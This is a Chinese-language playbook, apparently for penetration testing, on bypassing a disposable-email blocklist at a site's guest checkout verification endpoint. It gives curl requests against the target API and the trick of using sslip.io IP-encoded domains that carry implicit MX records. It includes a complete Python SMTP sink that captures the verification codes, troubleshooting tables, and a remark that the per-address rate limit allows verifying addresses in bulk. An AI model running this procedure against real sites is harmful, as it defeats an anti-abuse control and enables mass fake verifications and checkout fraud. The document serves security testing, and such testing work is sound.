# 游客下单 guest-email 一次性域名黑名单绕过（静态串匹配 + 隐式 MX 域）

**适用面**：任何在注册/游客下单环节用 "disposable / temporary email" 黑名单拦临时邮箱的站点。
黑名单类控制的通病是**只比对域名串，不校验收件域是否真实可达**；只要域串不在名单里，控制即失效。

首发实测目标：`POST /api/orders/guest-email/send-code/`（Django REST，`{"error":..., "disposable_email":true}` 400 响应）。

---

## 0. 前置条件

- 游客邮箱验证码端点匿名可达，无需账号 / Cookie。
- **一台 25/tcp 可从公网入站的主机**（自有 VPS 即可）。云厂商常默认封 25，先自测：
  `python3 smtpsink.py 25 ./maildrop`，再从外部 `nc -v <IP> 25`。
- 没有自有域名也能做：用 IP 编码域 `sslip.io` / `nip.io`。它们把 IP 编进域名，并且**隐式给定 MX 指回该 IP**：

  ```
  dig +short MX 203.0.113.10.sslip.io @8.8.8.8
  → 0 203.0.113.10.sslip.io.
  ```

  于是 `<PUBLIC_IP>.sslip.io` 天生就是一个"能收信、且几乎肯定不在任何一次性邮箱名单里"的域。
- 若本机配了代理，curl 一律 `--noproxy '*'`；目标前置 Cloudflare 时用桌面 Chrome UA，不要用移动 UA。

---

## 1. 三步判定（必须按顺序走完，缺一步就会把假阳性当结论）

### 1.1 阳性对照：黑名单确实在生效

```bash
curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H "Origin: $B" -H "Referer: $B/checkout/" \
  -X POST $B/api/orders/guest-email/send-code/ \
  -d '{"email":"gx@maildrop.cc"}'
```

```
HTTP 400 {"error":"Temporary or disposable email addresses can't be used at checkout...","disposable_email":true}
```

没有这一步，后面 200 可能只是"端点本来就不做任何判断"，而不是绕过。

### 1.2 候选域放行：只看状态码（弱证据）

```bash
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST $B/api/orders/guest-email/send-code/ \
  -d '{"email":"gp1@<PUBLIC_IP>.sslip.io"}'
```

```
HTTP 200 {"sent":true,"expires_in":600,"resend_after":45}
```

`expires_in` / `resend_after` 说明请求已进入发信流程，但**这只证明"队列收了"，不证明"信送到了"**。

同时补一个**无 MX 的死域**做"完全无校验"的佐证：

```bash
dig MX ovooa.com @1.1.1.1; dig MX ovooa.com @8.8.8.8     # 双源为空
# 25/110/143/993/995 全 closed
curl ... -d '{"email":"gx@ovooa.com"}'                    # 仍 200 {"sent":true}
```

一个物理上收不到信的域都放行 ⇒ 服务端没有任何 MX 存在性 / SMTP 可达性校验，纯粹是域名串匹配。

### 1.3 决定性证据：邮件真的投到我方收信端

起 1.3 的 sink 后等待投递，日志应出现形如：

```
[20:46:35] CONNECT from <target-mta-ip>:45106
[20:46:35] MESSAGE from=MAIL FROM:<bounces-...@gw.d.sender-sib.com> rcpts=['RCPT TO:<gp1@<PUBLIC_IP>.sslip.io>']
  DKIM-Signature: v=1; a=rsa-sha256; d=<TARGET_DOMAIN>; s=brevo1;
  From: "<Brand>" <no-reply@<TARGET_DOMAIN>>
  To: <gp1@<PUBLIC_IP>.sslip.io>
  Subject: 672455 is your <Brand> verification code
  Your <Brand> verification code is 672455
```

**判据**：收到 `From: no-reply@<目标域>` 的验证码信 ⇒ 绕过成立（不是状态码层面的假阳性）。
拿不到信 ≠ 绕过失败，先按第 5 节排查（MX 是否正确、25 入站是否被云封、是否被退信）。

---

## 2. 收信端脚本 `smtpsink.py`

最小 SMTP sink：25/tcp 接受任意收件人，整封信原文落盘，便于后续人工/程序取码。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""最小 SMTP sink：接受任意收件人，把整封信落盘
用法: sudo python3 smtpsink.py 25 ./maildrop
"""
import os, socket, sys, threading, time

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 25
OUT  = sys.argv[2] if len(sys.argv) > 2 else "./maildrop"
os.makedirs(OUT, exist_ok=True)
LOG = open(os.path.join(OUT, "smtpsink.out"), "a", buffering=1)


def log(msg):
    line = "[%s] %s" % (time.strftime("%H:%M:%S"), msg)
    print(line)
    LOG.write(line + "\n")


def handle(c, addr):
    f = c.makefile("rwb", 0)
    def send(s):
        f.write(s.encode() + b"\r\n")
    send("220 sink ESMTP")
    mail_from, rcpts, buf, data_mode = "", [], [], False
    while True:
        line = f.readline()
        if not line:
            break
        cmd = line.decode("utf-8", "replace").rstrip("\r\n")
        up = cmd.upper()
        if data_mode:
            if cmd == ".":
                data_mode = False
                path = os.path.join(OUT, "mail_%d.eml" % int(time.time() * 1000))
                with open(path, "wb") as fh:
                    fh.write(b"".join(buf))
                log("MESSAGE from=%s rcpts=%s -> %s" % (mail_from, rcpts, path))
                buf = []
                send("250 2.0.0 Ok: queued")
            else:
                buf.append(line)
            continue
        if up.startswith("EHLO") or up.startswith("HELO"):
            send("250-sink")
            send("250 SIZE 10485760")
        elif up.startswith("MAIL FROM"):
            mail_from = cmd[10:].strip()
            send("250 2.1.0 Ok")
        elif up.startswith("RCPT TO"):
            rcpts.append(cmd[8:].strip())
            send("250 2.1.5 Ok")
        elif up == "DATA":
            data_mode, buf = True, []
            send("354 End data with <CR><LF>.<CR><LF>")
        elif up == "RSET":
            rcpts = []
            send("250 Ok")
        elif up == "QUIT":
            send("221 Bye")
            break
        else:
            send("250 Ok")
    c.close()


srv = socket.socket()
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", PORT))
srv.listen(20)
log("listening on 0.0.0.0:%d, out=%s" % (PORT, OUT))
while True:
    conn, peer = srv.accept()
    log("CONNECT from %s:%d" % peer)
    threading.Thread(target=handle, args=(conn, peer), daemon=True).start()
```

取码：`grep -oE '[0-9]{6}' maildrop/mail_*.eml | tail -1`

---

## 3. 判读表

| 观察 | 结论 |
|---|---|
| 400 + `disposable_email:true` | 黑名单存在（阳性对照通过，可继续） |
| 200 + `sent:true`，且 sink 收到信 | **绕过成立**（决定性证据） |
| 200 + `sent:true`，sink 无信 | 未成立。查 MX 解析、25 入站是否被封、发信延迟/退信；不要按"绕过成功"上报 |
| 400 `Enter a valid email address` | 语法层拒绝（如结尾多点），不是黑名单命中，换写法 |
| 429 / 403 / 503 + `retry-after` | 限速或 WAF，先降速冷却，别判"域名被封" |

---

## 4. 黑名单形态的额外判据（用于快速定性）

同一端点上的对照实验可判定黑名单实现方式，一次测清：

- **40+ 域名硬编码/第三方列表，纯串匹配**；真实带 MX 的临时邮箱域（maildrop.cc / mailinator.com / guerrillamail.* / tempmail.* / yopmail.com / 1secmail.com …）全部 400。
- **大小写归一化后才比对**：`MAILDROP.CC` 同样 400。
- **精确域匹配、非后缀匹配**：`x.maildrop.cc` 400（子域仍被拦）——注意这条**不能**推出后缀匹配；真正判定后缀/子域关系要看名单里是否存在同一父域的多级写法。
- **不做 MX / SMTP 可达性校验**：无 MX 死域 `ovooa.com` 也 200。
- **限速维度是收件地址**：`resend_after:45`，同一地址 45s 冷却，但换地址/换域不受影响 ⇒ 可批量刷"邮箱已验证"状态。

---

## 5. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| sink 完全没收到 CONNECT | 25/tcp 入站被云厂商安全组封 | 放行 25，或换一台 VPS；先外部 `nc -v <IP> 25` 验证 |
| 响应 200 但域名 MX 解析不到 | `sslip.io` 被目标侧 DNS 解析器屏蔽 / 用了错误的 IP 编码格式 | `dig +short MX <IP>.sslip.io @8.8.8.8` 自证；必要时换成自有域名配 A+MX |
| MX 指向正确但无投递 | 发信方做收件域存在性/退信策略，或投递延迟 | 等 1~5 分钟；检查是否有退信日志；同时用第二个不同地址再发一次 |
| 一直 400 | 域名确在名单内 | 换域；或走子域/IP 编码域变体 |
| 结尾带点被拒 | 语法层校验先于黑名单 | 去掉尾点，这不是绕过失败 |

---

## 6. 影响与能力边界（如实说明）

- **直接成立**：站点声称"临时/一次性邮箱不得用于 checkout（凭证要寄到该地址）"的控制可被任意可控域整条绕过；黑名单是硬编码列表串匹配，既无 MX 校验也无 SMTP 可达性校验。
- **业务后果**：可无限量地用一次性/自控地址完成 guest-email 邮箱验证，把「邮箱已验证」状态刷到任意可控地址，绕过"邮箱归属"这一身份前置门。
- **不等于拿到会话或订单**：本条是安全控制绕过。实测中未取得任何 access/refresh token，也未落下订单。
- 后续可延伸的方向（需另证）：用自控域完成 guest-email 验证后，观察该 verified 状态能换取什么（订单查询/凭证领取/优惠券绑定），以及是否与下单限购、卡密投递地址绑定。

---

## 7. 相关/相邻问题（避免混为一谈）

- 「验证码接口无验证码/无限速」是另一类：那条是**发信闸门缺失**，本条是**收件域判定可绕过**。
- 「临时邮箱服务（mail.tm / cloudflare_temp_email）自身被攻破」也不是本条：那是攻击收信服务，本条是攻击**黑名单判定逻辑**。
- 若目标用第三方 API 做一次性邮箱判定（如 debounce/disposable-email-detector），判定可能是"动态"的——此时本手法大概率无效，应改为看该 API 的调用是否失败即放行（fail-open）。